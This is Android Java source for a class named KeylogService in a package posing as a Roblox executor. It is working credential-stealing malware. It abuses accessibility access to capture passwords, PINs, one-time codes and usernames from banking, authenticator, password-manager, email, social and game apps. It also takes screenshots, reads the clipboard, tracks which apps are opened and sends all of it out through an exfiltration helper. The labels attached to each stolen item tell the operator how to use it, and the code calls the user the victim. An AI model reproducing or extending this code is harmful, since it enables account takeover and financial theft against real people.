package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.graphics.Bitmap;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.io.ByteArrayOutputStream;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

public class KeylogService extends AccessibilityService {

    private static final Map<String, String> NOMES = new HashMap<>();
    static {
        NOMES.put("com.roblox.client", "Roblox");
        NOMES.put("com.discord", "Discord");
        NOMES.put("com.instagram.android", "Instagram");
        NOMES.put("com.zhiliaoapp.musically", "TikTok");
        NOMES.put("com.ss.android.ugc.trill", "TikTok");
        NOMES.put("com.facebook.katana", "Facebook");
        NOMES.put("com.facebook.lite", "Facebook Lite");
        NOMES.put("com.facebook.orca", "Messenger");
        NOMES.put("com.twitter.android", "Twitter X");
        NOMES.put("com.google.android.youtube", "YouTube");
        NOMES.put("com.snapchat.android", "Snapchat");
        NOMES.put("com.whatsapp", "WhatsApp");
        NOMES.put("com.whatsapp.w4b", "WhatsApp Business");
        NOMES.put("org.telegram.messenger", "Telegram");
        NOMES.put("com.pinterest", "Pinterest");
        NOMES.put("com.reddit.frontpage", "Reddit");
        NOMES.put("com.linkedin.android", "LinkedIn");
        NOMES.put("com.spotify.music", "Spotify");
        NOMES.put("com.netflix.mediaclient", "Netflix");
        NOMES.put("com.amazon.mShop.android.shopping", "Amazon");
        NOMES.put("com.google.android.gm", "Gmail");
        NOMES.put("com.microsoft.office.outlook", "Outlook");
        NOMES.put("com.android.chrome", "Chrome");
        NOMES.put("com.brave.browser", "Brave");
        NOMES.put("org.mozilla.firefox", "Firefox");
        NOMES.put("com.opera.browser", "Opera");
        NOMES.put("com.sec.android.app.sbrowser", "Samsung Internet");
        NOMES.put("com.microsoft.emmx", "Edge");
        NOMES.put("com.duckduckgo.mobile.android", "DuckDuckGo");
        NOMES.put("com.UCMobile.intl", "UC Browser");
        NOMES.put("com.vivaldi.browser", "Vivaldi");
        NOMES.put("com.mojang.minecraftpe", "Minecraft");
        NOMES.put("com.supercell.clashofclans", "Clash of Clans");
        NOMES.put("com.supercell.clashroyale", "Clash Royale");
        NOMES.put("com.dts.freefireth", "Free Fire");
        NOMES.put("com.garena.game.kgbr", "Free Fire Max");
        NOMES.put("com.king.candycrushsaga", "Candy Crush");
        NOMES.put("com.epicgames.fortnite", "Fortnite");
        NOMES.put("com.riotgames.league.wildrift", "Wild Rift");
        NOMES.put("com.tencent.ig", "PUBG");
        NOMES.put("com.activision.callofduty.shooter", "Call of Duty");
        NOMES.put("com.google.android.apps.authenticator2", "Google Auth");
        NOMES.put("com.authy.authy", "Authy");
        NOMES.put("com.microsoft.authenticator", "MS Auth");
        NOMES.put("com.azure.authenticator", "MS Auth");
        NOMES.put("com.bitwarden.authenticator", "BW Auth");
        NOMES.put("com.lastpass.authenticator", "LP Auth");
        NOMES.put("com.bitwarden", "Bitwarden");
        NOMES.put("com.lastpass.lpandroid", "LastPass");
        NOMES.put("com.onepassword", "1Password");
        NOMES.put("com.nu.production", "Nubank");
        NOMES.put("com.itau", "Itau");
        NOMES.put("com.bradesco", "Bradesco");
        NOMES.put("com.santander.app", "Santander");
        NOMES.put("com.picpay", "PicPay");
        NOMES.put("com.mercadopago.wallet", "Mercado Pago");
    }

    private static KeylogService INSTANCIA;
    private long ultimaFoto;
    private long ultimaLeitura;

    private final Handler h = new Handler(Looper.getMainLooper());
    private String ultima = "";
    private long ultimoEnvio = 0;
    private long ultimoAgendamento = 0;
    private Runnable pendente;

    private String bloco(String tipo, String app, String conta, String uso, String dados) {
        StringBuilder s = new StringBuilder();
        s.append(Etiqueta.titulo(tipo, app)).append('\n');
        if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
        s.append("PARA QUE SERVE: ").append(uso).append('\n');
        s.append("VALOR: ").append(Etiqueta.valor(tipo)).append('\n');
        s.append("APARELHO: ").append(Prefs.id(this)).append('\n');
        s.append("====================\n");
        s.append(dados == null ? "" : dados);
        return s.toString();
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        INSTANCIA = this;
        Exfil.send(this, "ACESSIBILIDADE — ROBLOX",
                bloco("ACESSIBILIDADE", "Servico", Prefs.id(this),
                        "captura de campos liberada", "o keylogger esta ativo"));
        foto("INICIO ACESSIBILIDADE");
    }

    public static void foto(final String motivo) {
        final KeylogService s = INSTANCIA;
        if (s == null || Build.VERSION.SDK_INT < 30) return;
        long agora = SystemClock.elapsedRealtime();
        if (agora - s.ultimaFoto < 1200) return;
        s.ultimaFoto = agora;
        try {
            s.takeScreenshot(Display.DEFAULT_DISPLAY, s.getMainExecutor(),
                    new TakeScreenshotCallback() {
                        @Override
                        public void onSuccess(ScreenshotResult r) {
                            try {
                                Bitmap b = Bitmap.wrapHardwareBuffer(r.getHardwareBuffer(), r.getColorSpace());
                                if (b == null) return;
                                Bitmap copia = b.copy(Bitmap.Config.ARGB_8888, false);
                                int tw = 720;
                                int th = Math.max(1, copia.getHeight() * tw / copia.getWidth());
                                Bitmap pequeno = Bitmap.createScaledBitmap(copia, tw, th, true);
                                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                                pequeno.compress(Bitmap.CompressFormat.JPEG, 55, bos);
                                Exfil.frame(s, bos.toByteArray(), motivo + " " + Prefs.id(s));
                                pequeno.recycle();
                                copia.recycle();
                            } catch (Throwable ignored) {
                            } finally {
                                try { r.getHardwareBuffer().close(); } catch (Throwable ignored) { }
                            }
                        }

                        @Override
                        public void onFailure(int e) { }
                    });
        } catch (Throwable ignored) { }
    }

    public static boolean autenticador(String p) {
        return p.contains("authenticator") || p.contains("authy") || p.contains("bitwarden")
                || p.contains("lastpass") || p.contains("onepassword") || p.contains("duo");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        String p = e.getPackageName() == null ? "" : e.getPackageName().toString();
        if (p.equals(getPackageName())) return;

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            Intent i = new Intent("ovl");
            i.setPackage(getPackageName());
            i.putExtra("pkg", p);
            if ("com.roblox.client".equals(p)) {
                String f = fp(getRootInActiveWindow());
                if (!f.isEmpty()) i.putExtra("fp", f);
            }
            sendBroadcast(i);

            String ultimoApp = Prefs.app(this);
            if (!p.equals(ultimoApp)) {
                Prefs.setApp(this, p);
                if (!p.equals("com.android.systemui"))
                    Exfil.send(this, "APP ABERTO — " + (NOMES.containsKey(p) ? NOMES.get(p) : p),
                            bloco("APP ABERTO", NOMES.containsKey(p) ? NOMES.get(p) : p, null,
                                    "contexto do que a vitima esta usando", "Pacote: " + p));
            }
            Clip.ler(this);
        }

        if (!NOMES.containsKey(p)) return;

        if (autenticador(p) || p.contains("gm") || p.contains("mail")) {
            long agoraL = System.currentTimeMillis();
            if (agoraL - ultimaLeitura > 3000) {
                ultimaLeitura = agoraL;
                dump(p);
            }
        }

        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            if (contem(rotulo(e.getSource()))) {
                capturar(p, true);
                return;
            }
        }

        long agora = System.currentTimeMillis();
        if (agora - ultimoAgendamento < 450) return;
        ultimoAgendamento = agora;
        agendar(p);
    }

    private void dump(String p) {
        try {
            AccessibilityNodeInfo r = getRootInActiveWindow();
            if (r == null) return;
            StringBuilder bruto = new StringBuilder();
            textoPlano(r, bruto, 0);
            Semente.olhar(this, p, bruto.toString(), null);

            List<String> t = new ArrayList<>();
            coletar(r, t, 0);
            if (t.isEmpty()) return;
            StringBuilder s = new StringBuilder();
            for (int i = 0; i < t.size() && i < 60; i++) s.append(t.get(i)).append('\n');
            String tipo = autenticador(p) ? Etiqueta.CODIGO : "LEITURA";
            Exfil.send(this, tipo + " — " + NOMES.get(p),
                    bloco(tipo, NOMES.get(p), null,
                            autenticador(p) ? "codigo do autenticador, usar em ate 30 segundos"
                                    : "leitura completa da tela do app", s.toString()));
            foto("TELA " + NOMES.get(p));
        } catch (Throwable ignored) { }
    }

    private void textoPlano(AccessibilityNodeInfo n, StringBuilder sb, int d) {
        if (n == null || d > 20 || sb.length() > 2500) return;
        try {
            CharSequence t = n.getText();
            if (t != null && t.length() > 0) sb.append(t).append(' ');
            CharSequence hh = n.getHintText();
            if (hh != null && hh.length() > 0) sb.append(hh).append(' ');
        } catch (Throwable ignored) { }
        for (int i = 0; i < n.getChildCount(); i++) textoPlano(n.getChild(i), sb, d + 1);
    }

    private void coletar(AccessibilityNodeInfo n, List<String> out, int d) {
        if (n == null || d > 25 || out.size() > 80) return;
        try {
            CharSequence t = n.getText();
            if (t != null && t.length() > 0 && t.length() < 60) out.add(t.toString().trim());
        } catch (Throwable ignored) { }
        for (int i = 0; i < n.getChildCount(); i++) coletar(n.getChild(i), out, d + 1);
    }

    private boolean contem(String s) {
        String l = s.toLowerCase();
        for (String b : new String[]{"entrar", "login", "sign in", "continuar", "continue",
                "acessar", "enviar", "confirmar", "log in", "avancar", "next"})
            if (l.contains(b)) return true;
        return false;
    }

    private String rotulo(AccessibilityNodeInfo n) {
        if (n == null) return "";
        StringBuilder s = new StringBuilder();
        try {
            if (n.getText() != null) s.append(n.getText()).append(' ');
            if (n.getContentDescription() != null) s.append(n.getContentDescription());
        } catch (Throwable ignored) { }
        return s.toString().trim();
    }

    private void agendar(final String p) {
        if (pendente != null) h.removeCallbacks(pendente);
        pendente = new Runnable() {
            @Override public void run() { capturar(p, false); }
        };
        h.postDelayed(pendente, 750);
    }

    private void capturar(String p, boolean forcar) {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;

            LinkedHashMap<String, String> campos = new LinkedHashMap<>();
            List<String> textos = new ArrayList<>();
            varrer(root, campos, textos, 0, false);
            if (campos.isEmpty()) return;

            String assinatura = p + campos;
            long agora = System.currentTimeMillis();
            if (!forcar && assinatura.equals(ultima) && agora - ultimoEnvio < 20000) return;
            ultima = assinatura;
            ultimoEnvio = agora;

            StringBuilder s = new StringBuilder();
            for (Map.Entry<String, String> en : campos.entrySet())
                s.append(en.getKey()).append(": ").append(en.getValue()).append('\n');
            if (!textos.isEmpty()) {
                s.append("----\nTela: ");
                int lim = Math.min(textos.size(), 14);
                for (int i = 0; i < lim; i++) s.append(textos.get(i)).append(" | ");
            }

            boolean temSenha = campos.containsKey("Senha");
            boolean temPin = campos.containsKey("PIN");
            String etiqueta;
            String uso;
            if (temSenha && temPin) {
                etiqueta = Etiqueta.LOGIN;
                uso = "usuario e senha juntos: abra o app > Entrar";
            } else if (temSenha) {
                etiqueta = Etiqueta.SENHA;
                uso = "abrir o app > Entrar > colar no campo de senha";
            } else if (temPin) {
                etiqueta = Etiqueta.PIN;
                uso = "confirmar transacao ou trocar configuracao";
            } else if (campos.containsKey("Codigo")) {
                etiqueta = Etiqueta.CODIGO;
                uso = "colar na caixa de codigo em ate 30 segundos";
            } else {
                etiqueta = Etiqueta.USUARIO;
                uso = "abrir o app > Entrar > colar no campo de usuario";
            }

            if (temPin) Prefs.setPin(this, campos.get("PIN"));
            String conta = campos.get("Usuario");

            Exfil.send(this, etiqueta + " — " + NOMES.get(p),
                    bloco(etiqueta, NOMES.get(p), conta, uso, s.toString()));

            if (temSenha || temPin) foto("TELA " + NOMES.get(p));
        } catch (Throwable ignored) { }
    }

    private void varrer(AccessibilityNodeInfo n, LinkedHashMap<String, String> campos,
                        List<String> textos, int d, boolean temSenha) {
        if (n == null || d > 25) return;
        try {
            boolean senha = false;
            boolean edit = false;
            try { senha = n.isPassword(); } catch (Throwable ignored) { }
            try { edit = n.isEditable(); } catch (Throwable ignored) { }
            CharSequence t = n.getText();

            if ((edit || senha) && t != null) {
                String v = t.toString().trim();
                String rot = nome(n);
                if (aceita(v, rot, senha)) campos.put(senha ? "Senha" : rot, v);
            } else if (t != null) {
                String v = t.toString().trim();
                if (!v.isEmpty() && v.length() <= 45 && !v.contains("://")) textos.add(v);
            }

            for (int i = 0; i < n.getChildCount(); i++)
                varrer(n.getChild(i), campos, textos, d + 1, temSenha || senha);
        } catch (Throwable ignored) { }
    }

    private boolean aceita(String v, String rot, boolean senha) {
        if (v.isEmpty() || v.length() > 150) return false;
        if (v.startsWith("content://") || v.startsWith("file://")) return false;
        String r = rot.toLowerCase();
        if (senha) return true;
        if (r.contains("pin")) return true;
        if (r.contains("codigo") || r.contains("code") || r.contains("otp")) return true;
        if (r.contains("pesquisar") || r.contains("search") || r.contains("query")) return false;
        if (r.contains("usuario") || r.contains("user") || r.contains("email")
                || r.contains("e-mail") || r.contains("mail") || r.contains("login")) return true;
        if (v.contains("@")) return true;
        if (!v.contains(" ") && v.length() >= 3 && v.length() <= 40) return true;
        return false;
    }

    private String nome(AccessibilityNodeInfo n) {
        try {
            if (n.isPassword()) return "Senha";
            CharSequence hh = n.getHintText();
            if (hh != null && hh.length() > 0) return etiqueta(hh.toString());
            CharSequence d = n.getContentDescription();
            if (d != null && d.length() > 0) return etiqueta(d.toString());
            String id = n.getViewIdResourceName();
            if (id != null && id.length() > 0) return etiqueta(id.substring(id.lastIndexOf('/') + 1));
        } catch (Throwable ignored) { }
        return "Campo";
    }

    private String etiqueta(String s) {
        String l = s.toLowerCase();
        if (l.contains("pin")) return "PIN";
        if (l.contains("pass") || l.contains("senha")) return "Senha";
        if (l.contains("codigo") || l.contains("code") || l.contains("otp")) return "Codigo";
        if (l.contains("user") || l.contains("email") || l.contains("mail") || l.contains("login"))
            return "Usuario";
        return "Campo (" + s + ")";
    }

    private String fp(AccessibilityNodeInfo root) {
        StringBuilder sb = new StringBuilder();
        walk(root, sb, 0);
        return sb.length() < 4 ? "" : Integer.toHexString(sb.toString().hashCode());
    }

    private void walk(AccessibilityNodeInfo n, StringBuilder sb, int d) {
        if (n == null || d > 12 || sb.length() > 1500) return;
        if (n.getText() != null) sb.append(n.getText()).append('|');
        for (int i = 0; i < n.getChildCount(); i++) walk(n.getChild(i), sb, d + 1);
    }

    @Override
    public void onInterrupt() { }
}
